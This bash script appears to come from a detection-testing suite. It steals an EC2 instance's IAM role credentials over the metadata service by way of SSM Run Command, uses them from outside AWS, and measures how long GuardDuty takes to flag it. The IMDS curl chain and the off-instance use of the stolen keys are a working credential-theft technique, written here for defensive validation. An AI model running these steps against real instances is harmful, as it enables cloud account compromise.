#!/usr/bin/env bash
# Instance role credentials stolen over IMDS and used from outside AWS (T1552.005).
# SSM Run Command reads the credentials on the instance, they are parsed here with
# read -r and used for two calls, never printed or written to disk. They are
# short-lived and the role can only list buckets. Expected finding:
# UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS.
source "$(dirname "$0")/../lib.sh"
source "$(dirname "$0")/../.stack.env"
FINDING_TYPE="${FINDING_TYPE:-UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS}"
TIMEOUT="${TIMEOUT:-2400}"

START="$(now_s)"
GRAB='T=$(curl -s -X PUT http://169.254.169.254/latest/api/token -H "X-aws-ec2-metadata-token-ttl-seconds: 60"); R=$(curl -s -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/iam/security-credentials/); curl -s -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/iam/security-credentials/$R | python3 -c "import json,sys;d=json.load(sys.stdin);print(d[\"AccessKeyId\"],d[\"SecretAccessKey\"],d[\"Token\"])"'
CID="$(as_sandbox aws ssm send-command --region "$REGION" --instance-ids "$INSTANCE" --document-name AWS-RunShellScript \
  --parameters "commands=['$GRAB']" --query 'Command.CommandId' --output text)"
sleep 8
read -r AK SK ST <<<"$(as_sandbox aws ssm get-command-invocation --region "$REGION" --command-id "$CID" --instance-id "$INSTANCE" \
  --query StandardOutputContent --output text)"
# Use the stolen credentials from this machine, which is outside AWS.
CALLS=0
for _ in 1 2 3; do
  AWS_ACCESS_KEY_ID="$AK" AWS_SECRET_ACCESS_KEY="$SK" AWS_SESSION_TOKEN="$ST" aws sts get-caller-identity >/dev/null 2>&1 && CALLS=$((CALLS+1))
  AWS_ACCESS_KEY_ID="$AK" AWS_SECRET_ACCESS_KEY="$SK" AWS_SESSION_TOKEN="$ST" aws s3api list-buckets --region "$REGION" >/dev/null 2>&1 && CALLS=$((CALLS+1))
  sleep 5
done
unset AK SK ST
echo "stolen credentials used for $CALLS calls; waiting up to ${TIMEOUT}s for GuardDuty"

read -r GID GTYPE GSEV GCREATED <<<"$(gd_wait "$INSTANCE" "$FINDING_TYPE" "$TIMEOUT")"
if [[ "$GID" == "none" ]]; then T_GD="none"; SH="n/a"; RB="n/a"; else
  T_GD="$(( $(now_s) - START ))"; SH="$(sh_wait "$INSTANCE" 600)"; RB="$(runbook_outcome "$GID")"; fi
record 01-leaked-instance-credentials \
  attack="IMDS credential theft used from outside AWS" account=sandbox instance="$INSTANCE" \
  successful_calls="$CALLS" expected_finding="$FINDING_TYPE" finding_id="$GID" finding_type="${GTYPE:-}" severity="${GSEV:-}" \
  detecting_service=guardduty seconds_to_guardduty="$T_GD" securityhub="$SH" forensics_runbook="$RB" \
  response="GuardDuty finding to security-findings; runbook reports, sandbox has no target role"
